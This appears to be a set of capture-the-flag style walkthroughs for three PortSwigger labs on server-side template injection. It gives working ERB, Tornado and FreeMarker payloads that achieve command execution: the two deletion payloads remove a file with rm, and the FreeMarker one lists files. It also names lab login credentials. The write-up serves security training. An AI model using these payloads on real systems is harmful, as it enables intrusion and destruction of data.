<details>
<summary>

### Practitioner [lab](https://portswigger.net/web-security/server-side-template-injection/exploiting/lab-server-side-template-injection-basic):<br>Basic server-side template injection

</summary>

- Solution

    1. View products, notice first product displays, `Unfortunately this product is out of stock`.
    2. Notice also the URL reflects that, `https://uuid.web-security-academy.net/?message=Unfortunately%20this%20product%20is%20out%20of%20stock`.
    3. Since lab description says it's an ERB template, payloads can be found in [HackTricks ERB (Ruby) section](https://book.hacktricks.xyz/pentesting-web/ssti-server-side-template-injection#erb-ruby).
    4. After testing with `<%= 7*7 %> = 49`, RCE can be achieved deleting `morale.txt` file like so.
        ```
        https://uuid.web-security-academy.net/?message=<%= system("rm morale.txt") %>
        ```

</details>

<details>
<summary>

### Practitioner [lab](https://portswigger.net/web-security/server-side-template-injection/exploiting/lab-server-side-template-injection-basic-code-context):<br>Basic server-side template injection (code context)

</summary>

- Solution

    1. Log in as `wiener:peter`.
    2. Use *"preferred name"* functionality.
    3. Make a comment.
    4. Notice *"preferred name"* is reflected at; `https://uuid.web-security-academy.net/post?postId=<postnumber>`.
    5. Change `POST` request to test for SSTI [Tornado](https://book.hacktricks.xyz/pentesting-web/ssti-server-side-template-injection#tornado-python) syntax.
        ```
        blog-post-author-display: {{7*7}}
        ```
    6. RCE to delete `morale.txt`. (Payload is ChatGPT generated from Bug Hunter plugin.)
        ```
        {{__import__('os').popen('rm morale.txt').read()}}
        ```

</details>

<details>
<summary>

### Practitioner [lab]()https://portswigger.net/web-security/server-side-template-injection/exploiting/lab-server-side-template-injection-using-documentation:<br>Server-side template injection using documentation

</summary>

- Solution

    1. Log in with credentials.
    2. Modify a post.
    3. Generate an error, and take note of the framework used (this is case "freemarker").
    4. use [HackTricks for freemarker](https://book.hacktricks.wiki/en/pentesting-web/ssti-server-side-template-injection/index.html#freemarker-java) to craft a payload.
    5. payload
        ```
        <#assign ex = "freemarker.template.utility.Execute"?new()>${ ex("ls")}
        ```

</details>
